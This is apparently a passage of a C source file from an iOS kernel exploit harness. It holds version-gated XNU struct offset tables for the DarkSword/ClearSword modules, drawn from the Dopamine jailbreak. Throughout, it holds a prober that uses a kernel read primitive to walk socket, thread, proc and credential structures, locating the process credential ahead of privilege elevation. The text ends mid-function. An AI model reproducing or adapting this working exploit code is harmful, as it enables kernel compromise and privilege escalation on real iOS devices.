#include "SwordOffsets.h"

#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#if defined(__APPLE__)
#include <unistd.h>
#endif

// ---------------------------------------------------------------------------
// Built-in version/chip table
//
// The defaults and the version gates mirror Dopamine's
// jbinfo_initialize_hardcoded_offsets() for the fields the DarkSword and
// ClearSword modules read. The table is selected with the exact Darwin version
// tuple and the arm64/arm64e subtype, never with a bare major-version compare.
//
// so_cred and so_last_pid are not independent constants: in the XNU layouts the
// exploit targets they sit immediately after each other in the socket object
// and track so_usecount (so_cred = so_usecount - 0x4c, so_last_pid = so_cred
// + 4). Deriving them keeps every version gate consistent automatically.
// ---------------------------------------------------------------------------

static int version_at_least(const uint32_t major, const uint32_t minor,
                            const uint32_t patch, const uint32_t want_major,
                            const uint32_t want_minor,
                            const uint32_t want_patch)
{
    if (major != want_major) return major > want_major;
    if (minor != want_minor) return minor > want_minor;
    return patch >= want_patch;
}

int sword_offsets_select(const sword_offset_env_t *env, sword_offset_set_t *out,
                         char *reason, size_t reason_size)
{
    if (!env || !out) {
        if (reason && reason_size) snprintf(reason, reason_size, "no environment");
        return -1;
    }

    const uint32_t M = env->darwin_major;
    const uint32_t m = env->darwin_minor;
    const uint32_t p = env->darwin_patch;

    // The DarkSword/ClearSword socket path exists from iOS 16 (Darwin 22) on.
    // iOS 15 needs the IOSurface fallback, which this harness does not ship.
    if (!version_at_least(M, m, p, 22, 0, 0)) {
        if (reason && reason_size) {
            snprintf(reason, reason_size,
                     "Darwin %u.%u.%u is below the iOS 16 socket-primitive baseline",
                     M, m, p);
        }
        return -1;
    }

    memset(out, 0, sizeof(*out));

    // inpcb
    out->inpcb_list_next  = 0x20;
    out->inpcb_list_prev  = 0x28;
    out->inpcb_pcbinfo    = 0x38;
    out->inpcb_socket     = 0x40;
    out->inpcb_icmp6filt  = 0x150;

    // inpcbinfo / kalloc_type_view
    out->inpcbinfo_ipi_zone             = 0x68;
    out->kalloc_type_view_kt_zv_zv_name = 0x10;

    // socket / protosw
    out->socket_proto    = 0x18;
    out->socket_usecount = 0x228;
    out->protosw_input   = 0x28;

    // thread / proc / proc_ro
    out->thread_ro       = 0x350;
    out->thread_ro_proc  = 0x10;
    out->proc_pid        = 0x68;
    out->proc_svuid      = 0x3c;
    out->proc_svgid      = 0x40;
    out->proc_flag       = 0x25c;
    out->proc_ro         = 0x18;
    out->proc_ro_ucred   = 0x20;
    out->proc_ro_csflags = 0x1c;

    // iOS 16+
    out->socket_usecount          = 0x22c;
    out->socket_background_thread = 0x288;

    if (version_at_least(M, m, p, 22, 4, 0)) { // iOS 16.4+
        out->proc_flag = 0x454;
    }
    if (version_at_least(M, m, p, 23, 1, 0)) { // iOS 17.1+
        out->inpcb_icmp6filt = 0x148;
        out->socket_usecount  = 0x24c;
    }
    if (version_at_least(M, m, p, 23, 4, 0)) { // iOS 17.4+
        out->socket_proto    = 0x20;
        out->socket_usecount = 0x254;
    }
    if (version_at_least(M, m, p, 24, 4, 0)) { // iOS 18.4+
        out->proc_svuid      = 0x38;
        out->proc_svgid      = 0x3c;
        out->proc_ro_ucred   = 0x28;
        out->proc_ro_csflags = 0x24;
    }
    if (version_at_least(M, m, p, 25, 0, 0)) { // iOS 26+
        out->socket_usecount = 0x23c;
    }

    out->socket_cred     = out->socket_usecount - 0x4c;
    out->socket_last_pid = out->socket_cred + 4;

    // Unslid kernel base used for the slide calculation.
    out->static_base = 0xfffffff007004000ULL;

    if (reason && reason_size) {
        snprintf(reason, reason_size, "table: Darwin %u.%u.%u %s", M, m, p,
                 env->is_arm64e ? "arm64e" : "arm64");
    }
    return 0;
}

void sword_offsets_describe(const sword_offset_set_t *set, char *buffer,
                            size_t buffer_size)
{
    if (!set || !buffer || buffer_size == 0) return;
    snprintf(buffer, buffer_size,
             "inpcb.list=%#llx/%#llx pcbinfo=%#llx socket=%#llx icmp6filt=%#llx "
             "ipi_zone=%#llx kt_name=%#llx socket.proto=%#llx usecount=%#llx "
             "cred=%#llx last_pid=%#llx protosw.input=%#llx staticBase=%#llx",
             (unsigned long long)set->inpcb_list_next,
             (unsigned long long)set->inpcb_list_prev,
             (unsigned long long)set->inpcb_pcbinfo,
             (unsigned long long)set->inpcb_socket,
             (unsigned long long)set->inpcb_icmp6filt,
             (unsigned long long)set->inpcbinfo_ipi_zone,
             (unsigned long long)set->kalloc_type_view_kt_zv_zv_name,
             (unsigned long long)set->socket_proto,
             (unsigned long long)set->socket_usecount,
             (unsigned long long)set->socket_cred,
             (unsigned long long)set->socket_last_pid,
             (unsigned long long)set->protosw_input,
             (unsigned long long)set->static_base);
}

// ---------------------------------------------------------------------------
// Live-kernel probe
// ---------------------------------------------------------------------------

/*
 * The kernel read used here is the ICMP6 filter transport: every access moves a
 * 32-byte window starting at whatever address is planted, and XNU validates that
 * window against the zone element containing it. Five device panics were all the
 * same message -
 *
 *   zone bound checks: buffer <obj>+0x80 of length 32 overflows object
 *   <obj> of size 144 in zone ...[cred]
 *
 * and all five were symbolized into this file (sword_offsets_probe ->
 * discover_chain -> chain_reachable -> probe_read64), never into the label code.
 * A candidate sweep turns a wrong value into an arbitrary address, and that
 * address then gets a 32-byte window placed on it, which overruns whatever zone
 * element really holds it.
 *
 * So the prober now only reads inside registered spans, and every window it
 * builds is end-anchored so that it cannot pass the end of its span:
 *
 *   window = min(at + 0x20, span_end) - 0x20   ...   window + 0x20 <= span_end
 *
 * A span may only be registered once the prober has evidence that the object
 * really is that big:
 *   0x20  the first 32 bytes of any zone element (all elements we chase are >= 0x40)
 *   0x90  a credential - the element size was measured from the panic logs, and
 *         the uid/refcnt shape in the first 0x20 bytes has to match first
 *   0x80  a struct-like pointer (a kernel pointer visible in its head) - windows
 *         then live in [ptr+0x60, ptr+0x80), which cannot straddle an element of
 *         size >= 0x40
 *   0xc00 / 0x1100  a thread or a proc, and only after the mutual queue-chain
 *         test at offset 0 has passed (struct thread begins with th_* links and
 *         struct proc with p_list; a credential begins with an rwlock, so the
 *         test rejects exactly the pointers that caused the panics)
 */
#define PROBE_WINDOW 0x20
#define PROBE_SPANS  24

typedef struct {
    uint64_t base;
    uint64_t limit;
} probe_span_t;

typedef struct {
    const sword_offset_env_t *env;
    sword_mem_read_fn read;
    void *read_context;
    unsigned reads;
    unsigned refusals;
    unsigned span_count;
    probe_span_t spans[PROBE_SPANS];
} probe_ctx;


static int is_kptr_ptr(uint64_t value)
{
    return (value & 0xffff000000000000ULL) == 0xffff000000000000ULL;
}

static int is_kptr(uint64_t value)
{
    return is_kptr_ptr(value);
}

static int in_kernel_range(probe_ctx *ctx, uint64_t value)
{
    if (!is_kptr(value)) return 0;
    if (value < ctx->env->kernel_base) return 0;
    return value - ctx->env->kernel_base < 0x10000000ULL;
}

static void probe_add_span(probe_ctx *ctx, uint64_t base, uint64_t limit)
{
    for (unsigned i = 0; i < ctx->span_count; i++) {
        if (ctx->spans[i].base == base) {
            if (limit > ctx->spans[i].limit) {
                ctx->spans[i].limit = limit;
            }
            return;
        }
    }
    if (ctx->span_count < PROBE_SPANS) {
        ctx->spans[ctx->span_count].base = base;
        ctx->spans[ctx->span_count].limit = limit;
        ctx->span_count++;
    }
}

static const probe_span_t *probe_span_at(probe_ctx *ctx, uint64_t address)
{
    const probe_span_t *best = NULL;
    for (unsigned i = 0; i < ctx->span_count; i++) {
        uint64_t base = ctx->spans[i].base;
        if (address >= base && address < base + ctx->spans[i].limit) {
            if (!best || base > best->base) {
                best = &ctx->spans[i];
            }
        }
    }
    return best;
}

static int probe_read(probe_ctx *ctx, uint64_t address, void *buffer,
                      size_t size)
{
    if (!ctx->read || !buffer || size == 0) return -1;
    uint8_t *out = (uint8_t *)buffer;

    for (size_t done = 0; done < size; ) {
        uint64_t at = address + done;
        const probe_span_t *span = probe_span_at(ctx, at);
        if (!span || span->limit < PROBE_WINDOW ||
            at + (size - done) > span->base + span->limit) {
            ctx->refusals++;
            return -1;
        }
        uint64_t win = at;
        if (win + PROBE_WINDOW > span->base + span->limit) {
            win = span->base + span->limit - PROBE_WINDOW;
        }
        if (win > at) {
            ctx->refusals++;
            return -1;
        }
        uint8_t tmp[PROBE_WINDOW];
        memset(tmp, 0, sizeof(tmp));
        ctx->reads++;
        if (ctx->read(win, tmp, PROBE_WINDOW, ctx->read_context) != 0) {
            return -1;
        }
        size_t skip = (size_t)(at - win);
        if (skip >= PROBE_WINDOW) return -1;
        size_t take = PROBE_WINDOW - skip;
        if (take > size - done) take = size - done;
        memcpy(out + done, tmp + skip, take);
        done += take;
    }
    return 0;
}

static int probe_read64(probe_ctx *ctx, uint64_t address, uint64_t *value)
{
    return probe_read(ctx, address, value, sizeof(*value));
}

static int probe_read32(probe_ctx *ctx, uint64_t address, uint32_t *value)
{
    return probe_read(ctx, address, value, sizeof(*value));
}

// Claim the first 32 bytes of a zone element: always safe, and enough to look at
// a head before deciding anything bigger.
static int probe_open_ptr(probe_ctx *ctx, uint64_t ptr)
{
    if (!is_kptr_ptr(ptr)) return -1;
    probe_add_span(ctx, ptr, PROBE_WINDOW);
    return 0;
}

static uint64_t probe_head_word(probe_ctx *ctx, uint64_t ptr, uint64_t off)
{
    uint64_t v = 0;
    if (probe_open_ptr(ctx, ptr) != 0) return 0;
    if (probe_read64(ctx, ptr + off, &v) != 0) return 0;
    return v;
}

// Claim 0x80 from the head of a pointer we are about to sweep. This is the
// permissive level: windows built inside it end-anchored land in [ptr+0x60,
// ptr+0x80), which is contained by every zone element of size >= 0x80 (cred is
// 0x90, inpcb 0x3xx, socket 0x3xx, protosw 0x60 aligned) and by most smaller
// ones, because the boundaries of 0x20/0x30/0x40/0x50/0x90-sized elements never
// fall inside that window. Requiring a kernel pointer in the head would have been
// stricter but wrong: struct inpcb holds no pointer before +0x20, and the peer of
// an inpcb list entry is exactly the case that needs to be readable.
// Anything deeper than 0x80 must go through probe_trust_chain_head instead.
static int probe_trust_ptr(probe_ctx *ctx, uint64_t ptr)
{
    if (probe_open_ptr(ctx, ptr) != 0) return -1;
    probe_add_span(ctx, ptr, 0x80);
    return 0;
}

// thread_t and proc_t both begin with a doubly linked queue chain whose links
// point back at the object. Verifying it costs three 32-byte reads, all inside
// the 0x20 head claim, and it is what authorizes chasing offsets such as 0x350.
static int probe_trust_chain_head(probe_ctx *ctx, uint64_t ptr, uint64_t limit)
{
    uint64_t next = probe_head_word(ctx, ptr, 0x00);
    uint64_t prev = probe_head_word(ctx, ptr, 0x08);
    if (!is_kptr(next) || !is_kptr(prev)) return 0;
    if (probe_open_ptr(ctx, next) != 0 || probe_open_ptr(ctx, prev) != 0) return 0;
    uint64_t back_from_next = 0, back_from_prev = 0;
    probe_read64(ctx, next + 0x08, &back_from_next);
    probe_read64(ctx, prev + 0x00, &back_from_prev);
    if (back_from_next != ptr && back_from_prev != ptr) return 0;
    probe_add_span(ctx, ptr, limit);
    return 1;
}

static uint64_t distance(uint64_t a, uint64_t b)
{
    return a > b ? a - b : b - a;
}

static size_t bounded_strlen(const char *s, size_t max)
{
    size_t n = 0;
    while (n < max && s[n] != 0) n++;
    return n;
}

static void report_append(char *report, size_t report_size, const char *fmt,
                          ...)
{
    if (!report || report_size == 0) return;
    size_t used = bounded_strlen(report, report_size);
    if (used >= report_size - 1) return;
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(report + used, report_size - used, fmt, ap);
    va_end(ap);
}

typedef int (*match_fn)(probe_ctx *, uint64_t offset, void *opaque);

// Pick the matching offset closest to the table value.
static int pick_closest(probe_ctx *ctx, uint64_t base, uint64_t step,
                        uint64_t count, uint64_t table_value, match_fn matches,
                        void *match_ctx, uint64_t *chosen)
{
    uint64_t best = 0;
    uint64_t best_distance = UINT64_MAX;
    for (uint64_t i = 0; i < count; i++) {
        uint64_t offset = base + i * step;
        if (matches(ctx, offset, match_ctx)) {
            uint64_t d = distance(offset, table_value);
            if (d < best_distance) {
                best_distance = d;
                best = offset;
            }
        }
    }
    if (best_distance == UINT64_MAX) return 0;
    *chosen = best;
    return 1;
}

struct value_at_ctx {
    uint64_t base;
    uint64_t expected;
};

static int match_value32_at(probe_ctx *ctx, uint64_t offset, void *opaque)
{
    struct value_at_ctx *m = opaque;
    uint32_t v = 0;
    if (probe_read32(ctx, m->base + offset, &v) != 0) return 0;
    return (uint64_t)v == m->expected;
}

struct usecount_ctx {
    uint64_t socket;
};

static int match_usecount(probe_ctx *ctx, uint64_t offset, void *opaque)
{
    struct usecount_ctx *m = opaque;
    uint64_t v = 0;
    if (probe_read64(ctx, m->socket + offset, &v) != 0) return 0;
    // krw_sockets_leak_forever() added 0x0000100100001001 to the 64-bit field.
    return (v >> 32) == 0x00001001ULL && (uint32_t)v != 0;
}

struct kptr_at_ctx {
    uint64_t base;
    int must_be_text;
};

static int match_kptr_at(probe_ctx *ctx, uint64_t offset, void *opaque)
{
    struct kptr_at_ctx *m = opaque;
    uint64_t v = 0;
    if (probe_read64(ctx, m->base + offset, &v) != 0) return 0;
    if (!is_kptr(v)) return 0;
    return m->must_be_text ? in_kernel_range(ctx, v) : 1;
}

struct socket_cred_ctx {
    probe_ctx *ctx;
    uint32_t uid;
    uint32_t gid;
};

static int read_ucred_shape(probe_ctx *ctx, uint64_t candidate,
                            uint32_t uid, uint32_t gid)
{
    uint8_t cred[0x80];
    // A zone element is never placed so that a 0x80-byte object crosses a page
    // boundary, so a candidate that would cross one is not a zone element and
    // must not be followed. The socket transport reads in 32-byte units and
    // realigns to stay inside a page, but keeping the guard here means the
    // prober never asks the primitive to walk an arbitrary address.
    if (!is_kptr(candidate)) return 0;
    if ((candidate & 0xfffULL) + sizeof(cred) > 0x1000ULL) return 0;
    if (probe_open_ptr(ctx, candidate) != 0) return 0;

    // Look at the head before claiming anything larger: cr_ref is a small
    // reference count and the first three uid fields all equal ours. Credentials
    // that fail this are the misread candidates that produced the panics.
    uint8_t head[PROBE_WINDOW];
    uint32_t head_ref = 0, head_uid = 0, head_ruid = 0;
    if (probe_read(ctx, candidate, head, sizeof(head)) != 0) return 0;
    memcpy(&head_ref, head + 0x10, 4);
    memcpy(&head_uid, head + 0x18, 4);
    memcpy(&head_ruid, head + 0x1c, 4);
    if (head_ref == 0 || head_ref > 0x10000u) return 0;
    if (head_uid != uid || head_ruid != uid) return 0;

    // 0x90 is the cred zone element size measured from the device panic logs.
    probe_add_span(ctx, candidate, 0x90);
    if (probe_read(ctx, candidate, cred, sizeof(cred)) != 0) return 0;
    // Avoid cr_* identifiers: <sys/ucred.h> on the iPhoneOS SDK #defines cr_gid.
    uint32_t seen_uid, seen_ruid, seen_svuid, seen_gid, seen_rgid, seen_svgid;
    uint64_t label;
    memcpy(&seen_uid, cred + 0x18, 4);
    memcpy(&seen_ruid, cred + 0x1c, 4);
    memcpy(&seen_svuid, cred + 0x20, 4);
    memcpy(&seen_gid, cred + 0x28, 4);
    memcpy(&seen_rgid, cred + 0x68, 4);
    memcpy(&seen_svgid, cred + 0x6c, 4);
    memcpy(&label, cred + 0x78, 8);
    if (seen_uid != uid || seen_ruid != uid || seen_svuid != uid) return 0;
    if (seen_gid != gid || seen_rgid != gid || seen_svgid != gid) return 0;
    return is_kptr(label);
}

static int match_socket_cred(probe_ctx *ctx, uint64_t offset, void *opaque)
{
    struct socket_cred_ctx *m = opaque;
    uint64_t v = 0;
    if (probe_read64(ctx, m->ctx->env->rw_socket + offset, &v) != 0) return 0;
    return read_ucred_shape(m->ctx, v, m->uid, m->gid);
}

struct pcb_socket_ctx {
    uint64_t pcb;
    uint64_t socket;
};

static int match_pcb_socket(probe_ctx *ctx, uint64_t offset, void *opaque)
{
    struct pcb_socket_ctx *m = opaque;
    uint64_t v = 0;
    if (probe_read64(ctx, m->pcb + offset, &v) != 0) return 0;
    return v == m->socket;
}

struct filter_ctx {
    uint64_t control_pcb;
    uint64_t rw_pcb;
};

static int match_icmp6filt(probe_ctx *ctx, uint64_t offset, void *opaque)
{
    struct filter_ctx *m = opaque;
    uint64_t v = 0;
    if (probe_read64(ctx, m->control_pcb + offset, &v) != 0) return 0;
    if (!is_kptr(v) || v < m->rw_pcb) return 0;
    uint64_t delta = v - m->rw_pcb;
    return delta >= 0x100 && delta <= 0x200;
}

struct protosw_text_ctx {
    probe_ctx *ctx;
    uint64_t protosw;
};

static int match_protosw_text(probe_ctx *ctx, uint64_t offset,
                              void *opaque)
{
    struct protosw_text_ctx *m = opaque;
    uint64_t v = 0;
    if (probe_read64(ctx, m->protosw + offset, &v) != 0) return 0;
    return in_kernel_range(m->ctx, v);
}

// kt_zv_zv_name points at the zone's name string ("IPOCTL", "IN PCB", ...).
// Requiring printable text is what separates a real zone pointer from the
// hundreds of ordinary kernel pointers a zone element happens to contain.
static int looks_like_kernel_string(probe_ctx *ctx, uint64_t value)
{
    if (!is_kptr(value)) return 0;
    if (probe_open_ptr(ctx, value) != 0) return 0;
    uint8_t bytes[12];
    if (probe_read(ctx, value, bytes, sizeof(bytes)) != 0) return 0;
    unsigned printable = 0;
    for (unsigned i = 0; i < sizeof(bytes); i++) {
        uint8_t c = bytes[i];
        if (c >= 'A' && c <= 'Z') printable++;
        else if (c >= 'a' && c <= 'z') printable++;
        else if (c >= '0' && c <= '9') printable++;
        else if (c == '_' || c == '.' || c == '-' || c == ' ') printable++;
        else if (c == 0) break;
        else return 0;
    }
    return printable >= 4;
}

// The three-level pcb -> pcbinfo -> ipi_zone -> kt_zv_zv_name probe needs the
// candidate offsets for the outer levels while searching the inner one, so it
// is implemented directly instead of through pick_closest.
static int probe_pcbinfo_chain(probe_ctx *ctx, sword_offset_set_t *set,
                               unsigned *ok, unsigned *fixed)
{
    uint64_t pcbinfo = 0, zone = 0, name = 0;

    if (probe_read64(ctx, ctx->env->rw_socket_pcb + set->inpcb_pcbinfo,
                     &pcbinfo) == 0 &&
        is_kptr(pcbinfo) && probe_trust_ptr(ctx, pcbinfo) == 0 &&
        probe_read64(ctx, pcbinfo + set->inpcbinfo_ipi_zone, &zone) == 0 &&
        is_kptr(zone) && probe_trust_ptr(ctx, zone) == 0 &&
        probe_read64(ctx, zone + set->kalloc_type_view_kt_zv_zv_name,
                     &name) == 0 &&
        looks_like_kernel_string(ctx, name)) {
        *ok += 3;
        return 1;
    }

    for (uint64_t pcb_off = 0; pcb_off < 0x90; pcb_off += 8) {
        if (probe_read64(ctx, ctx->env->rw_socket_pcb + pcb_off, &pcbinfo) != 0)
            continue;
        if (!is_kptr(pcbinfo)) continue;
        if (probe_trust_ptr(ctx, pcbinfo) != 0) continue;
        for (uint64_t zone_off = 0; zone_off < 0x78; zone_off += 8) {
            if (probe_read64(ctx, pcbinfo + zone_off, &zone) != 0) continue;
            if (!is_kptr(zone)) continue;
            if (probe_trust_ptr(ctx, zone) != 0) continue;
            for (uint64_t name_off = 0; name_off < 0x40; name_off += 8) {
                if (probe_read64(ctx, zone + name_off, &name) != 0) continue;
                if (!looks_like_kernel_string(ctx, name)) continue;
                if (pcb_off != set->inpcb_pcbinfo) {
                    set->inpcb_pcbinfo = pcb_off;
                    (*fixed)++;
                } else {
                    (*ok)++;
                }
                if (zone_off != set->inpcbinfo_ipi_zone) {
                    set->inpcbinfo_ipi_zone = zone_off;
                    (*fixed)++;
                } else {
                    (*ok)++;
                }
                if (name_off != set->kalloc_type_view_kt_zv_zv_name) {
                    set->kalloc_type_view_kt_zv_zv_name = name_off;
                    (*fixed)++;
                } else {
                    (*ok)++;
                }
                return 1;
            }
        }
    }
    return 0;
}

// Discover the socket -> thread -> thread_ro -> proc -> proc_ro -> ucred chain.
//
// so_background_thread moves between releases, and so does thread_t_ro, so none
// of them may be trusted from the table alone. The chain is recognised by its
// observable end state instead: the proc it lands on must report this process's
// pid, and its proc_ro must point back at the credential the socket itself
// holds. Candidates are tried table-value-first, so a supported release pays the
// cheap path and an unsupported one still converges.
struct cand_list {
    uint64_t table;
    const uint64_t *extra;
    unsigned count;
};

static uint64_t candidate_at(const struct cand_list *c, unsigned i)
{
    if (i == 0) return c->table;
    return c->extra[i - 1];
}

static unsigned candidate_count(const struct cand_list *c)
{
    return c->count + 1;
}

static int chain_reachable(probe_ctx *ctx, uint64_t thread, uint64_t thread_ro_off,
                           uint64_t ro_proc_off, uint64_t pid_off, uint32_t pid)
{
    uint64_t thread_ro = 0, proc = 0;
    uint32_t seen_pid = 0;
    // thread_ro sits at 0x350 on this release, so the value in so_background_thread
    // has to be a real thread before a window is placed that far into it: a
    // credential found there instead is precisely what overran the zone.
    if (!probe_trust_chain_head(ctx, thread, 0xc00)) return 0;
    if (probe_read64(ctx, thread + thread_ro_off, &thread_ro) != 0) return 0;
    if (!is_kptr(thread_ro)) return 0;
    if (probe_read64(ctx, thread_ro + ro_proc_off, &proc) != 0) return 0;
    if (!is_kptr(proc)) return 0;
    if (!probe_trust_chain_head(ctx, proc, 0x1100)) return 0;
    if (probe_read32(ctx, proc + pid_off, &seen_pid) != 0) return 0;
    return seen_pid == pid;
}

// proc.svuid / proc.svgid move between releases (iOS 18.4 shifted both). They
// are identified by their value: before elevation they hold the real uid/gid.
static void discover_proc_ids(probe_ctx *ctx, sword_offset_set_t *set,
                              uint64_t proc)
{
    static const uint64_t svuid_extras[] = { 0x38, 0x3c, 0x40, 0x44, 0x34 };
    static const uint64_t svgid_extras[] = { 0x3c, 0x40, 0x44, 0x38, 0x48 };
    uint64_t probes[7];

    probes[0] = set->proc_svuid ? set->proc_svuid : 0x3c;
    for (unsigned i = 0; i < sizeof(svuid_extras) / sizeof(svuid_extras[0]); i++) {
        probes[i + 1] = svuid_extras[i];
    }
    for (unsigned i = 0; i < sizeof(probes) / sizeof(probes[0]); i++) {
        uint32_t v = 0;
        if (probe_read32(ctx, proc + probes[i], &v) == 0 &&
            v == ctx->env->uid) {
            set->proc_svuid = probes[i];
            break;
        }
    }

    probes[0] = set->proc_svgid ? set->proc_svgid : 0x40;
    for (unsigned i = 0; i < sizeof(svgid_extras) / sizeof(svgid_extras[0]); i++) {
        probes[i + 1] = svgid_extras[i];
    }
    for (unsigned i = 0; i < sizeof(probes) / sizeof(probes[0]); i++) {
        uint32_t v = 0;
        if (probe_read32(ctx, proc + probes[i], &v) == 0 &&
            v == ctx->env->gid) {
            set->proc_svgid = probes[i];
            break;
        }
    }
}

static int discover_chain(probe_ctx *ctx, sword_offset_set_t *set,
                          sword_offset_runtime_t *runtime, unsigned *ok,
                          unsigned *fixed, char *report, size_t report_size)
{
    uint64_t want_bt = set->socket_background_thread;
    uint64_t want_tr = set->thread_ro;
    uint64_t want_trp = set->thread_ro_proc;
    uint64_t want_pid = set->proc_pid;
    uint64_t want_pro = set->proc_ro;
    uint64_t want_cru = set->proc_ro_ucred;

    if (!runtime || !ctx->env->rw_socket) return 0;

    static const uint64_t thread_ro_extras[] = {
        0x358, 0x360, 0x348, 0x340, 0x318, 0x310, 0x320, 0x328, 0x300, 0x308,
        0x370, 0x378, 0x380
    };
    static const uint64_t ro_proc_extras[] = { 0x8, 0x18, 0x20 };
    static const uint64_t pid_extras[] = { 0x60, 0x70, 0x68, 0x40 };

    struct cand_list thread_ro_c = { set->thread_ro ? set->thread_ro : 0x350,
                                     thread_ro_extras,
                                     sizeof(thread_ro_extras) /
                                         sizeof(thread_ro_extras[0]) };
    struct cand_list ro_proc_c = { set->thread_ro_proc ? set->thread_ro_proc : 0x10,
                                   ro_proc_extras,
                                   sizeof(ro_proc_extras) /
                                       sizeof(ro_proc_extras[0]) };
    struct cand_list pid_c = { set->proc_pid ? set->proc_pid : 0x68, pid_extras,
                               sizeof(pid_extras) / sizeof(pid_extras[0]) };

    uint64_t socket = ctx->env->rw_socket;
    for (uint64_t bt = 0x1c0; bt < 0x340; bt += 8) {
        uint64_t thread = 0;
        if (probe_read64(ctx, socket + bt, &thread) != 0) continue;
        if (!is_kptr(thread)) continue;
        for (unsigned a = 0; a < candidate_count(&thread_ro_c); a++) {
            for (unsigned b = 0; b < candidate_count(&ro_proc_c); b++) {
                for (unsigned c = 0; c < candidate_count(&pid_c); c++) {
                    if (!chain_reachable(ctx, thread, candidate_at(&thread_ro_c, a),
                                         candidate_at(&ro_proc_c, b),
                                         candidate_at(&pid_c, c),
                                         ctx->env->pid)) {
                        continue;
                    }
                    set->socket_background_thread = bt;
                    set->thread_ro = candidate_at(&thread_ro_c, a);
                    set->thread_ro_proc = candidate_at(&ro_proc_c, b);
                    set->proc_pid = candidate_at(&pid_c, c);
                    runtime->proc_found = 0;
                    if (bt == want_bt) (*ok)++; else (*fixed)++;
                    if (set->thread_ro == want_tr) (*ok)++; else (*fixed)++;
                    if (set->thread_ro_proc == want_trp) (*ok)++; else (*fixed)++;
                    if (set->proc_pid == want_pid) (*ok)++; else (*fixed)++;

                    uint64_t thread_ro = 0, proc = 0;
                    probe_read64(ctx, thread + set->thread_ro, &thread_ro);
                    probe_read64(ctx, thread_ro + set->thread_ro_proc, &proc);
                    report_append(report, report_size,
                                  "chain: so_background_thread=%#llx "
                                  "thread_t_ro=%#llx thread_ro_proc=%#llx "
                                  "proc.pid=%#llx proc=%#llx\n",
                                  (unsigned long long)bt,
                                  (unsigned long long)set->thread_ro,
                                  (unsigned long long)set->thread_ro_proc,
                                  (unsigned long long)set->proc_pid,
                                  (unsigned long long)proc);
                    runtime->proc = proc;
                    discover_proc_ids(ctx, set, proc);

                    // Resolve proc_ro and proc_ro.ucred against the socket
                    // credential so both are confirmed, not assumed.
                    static const uint64_t proc_ro_extras[] = { 0x10, 0x20, 0x8 };
                    static const uint64_t ro_ucred_extras[] = { 0x28, 0x18, 0x30,
                                                                0x20 };
                    struct cand_list pro_c = {
                        set->proc_ro ? set->proc_ro : 0x18, proc_ro_extras,
                        sizeof(proc_ro_extras) / sizeof(proc_ro_extras[0]) };
                    struct cand_list cru_c = {
                        set->proc_ro_ucred ? set->proc_ro_ucred : 0x20,
                        ro_ucred_extras,
                        sizeof(ro_ucred_extras) / sizeof(ro_ucred_extras[0]) };

                    uint64_t socket_cred = 0;
                    if (set->socket_cred) {
                        probe_read64(ctx, socket + set->socket_cred,
                                     &socket_cred);
                    }
                    for (unsigned d = 0; d < candidate_count(&pro_c); d++) {
                        uint64_t proc_ro = 0;
                        if (probe_read64(ctx, proc + candidate_at(&pro_c, d),
                                         &proc_ro) != 0) {
                            continue;
                        }
                        if (!is_kptr(proc_ro)) continue;
                        for (unsigned e = 0; e < candidate_count(&cru_c); e++) {
                            uint64_t ucred = 0;
                            if (probe_read64(ctx,
                                             proc_ro + candidate_at(&cru_c, e),
                                             &ucred) != 0) {
                                continue;
                            }
                            if (!is_kptr(ucred)) continue;
                            if (socket_cred && ucred != socket_cred) continue;
                            set->proc_ro = candidate_at(&pro_c, d);
                            set->proc_ro_ucred = candidate_at(&cru_c, e);
                            if (set->proc_ro == want_pro) (*ok)++;
                            else (*fixed)++;
                            if (set->proc_ro_ucred == want_cru) (*ok)++;
                            else (*fixed)++;
                            runtime->proc_ro = proc_ro;
                            runtime->ucred = ucred;
                            runtime->proc_found = 1;
                            report_append(
                                report, report_size,
                                "proc_ro=%#llx (+%#llx) ucred=%#llx (+%#llx)\n",
                                (unsigned long long)proc_ro,
                                (unsigned long long)set->proc_ro,
                                (unsigned long long)ucred,
                                (unsigned long long)set->proc_ro_ucred);
                            return 1;
                        }
                    }
                    return 1;
                }
            }
        }
    }
    return 0;
}

int sword_offsets_probe(const sword_offset_env_t *env,
                        sword_mem_read_fn read, void *read_context,
                        sword_offset_set_t *set,
                        sword_offset_runtime_t *runtime,
                        unsigned *confirmed, unsigned *corrected,
                        char *report, size_t report_size)
{
    if (report && report_size) report[0] = '\0';
    if (confirmed) *confirmed = 0;
    if (corrected) *corrected = 0;
    if (!env || !set) return -1;

    if (!read) {
        report_append(report, report_size,
                      "offset probe: no kernel read primitive; table values kept.\n");
        return 0;
    }
    if (report && report_size) {
        report_append(report, report_size,
                      "offset probe: reads are span-gated (0x20 head, 0x90 cred, "
                      "chain heads only beyond 0x80).\n");
    }

    probe_ctx ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.env = env;
    ctx.read = read;
    ctx.read_context = read_context;

    // The caller found these two by value matching (so_proto, inpcb list links,
    // icmp6filt), so their element sizes are treated as known. The sweeps below
    // stay inside them.
    probe_add_span(&ctx, env->rw_socket, 0x320);
    probe_add_span(&ctx, env->rw_socket_pcb, 0x280);

    unsigned ok = 0, fixed = 0;

    // --- socket.usecount -------------------------------------------------
    {
        struct usecount_ctx m;
        m.socket = env->rw_socket;
        (void)0;
        uint64_t chosen = 0;
        if (pick_closest(&ctx, 0, 4, 0x2c0 / 4, set->socket_usecount,
                         match_usecount, &m, &chosen)) {
            if (chosen == set->socket_usecount) ok++;
            else { set->socket_usecount = chosen; fixed++; }
        }
    }

    // --- socket.cred / socket.last_pid ----------------------------------
    {
        struct socket_cred_ctx m;
        m.ctx = &ctx;
        m.uid = env->uid;
        m.gid = env->gid;
        uint64_t chosen = 0;
        if (pick_closest(&ctx, 0, 8, 0x300 / 8, set->socket_cred,
                         match_socket_cred, &m, &chosen)) {
            if (chosen == set->socket_cred) ok++;
            else { set->socket_cred = chosen; fixed++; }
        }

        uint64_t pid_off = 0;
        uint32_t pid_value = 0;
        int have_pid = 0;
        if (set->socket_cred &&
            probe_read32(&ctx, env->rw_socket + set->socket_cred + 4,
                         &pid_value) == 0 &&
            pid_value == env->pid) {
            pid_off = set->socket_cred + 4;
            have_pid = 1;
        }
        if (!have_pid) {
            struct value_at_ctx vm;
            vm.base = env->rw_socket;
            vm.expected = env->pid;
            if (pick_closest(&ctx, 0, 4, 0x300 / 4, set->socket_last_pid,
                             match_value32_at, &vm, &pid_off)) {
                have_pid = 1;
            }
        }
        if (have_pid) {
            if (pid_off == set->socket_last_pid) ok++;
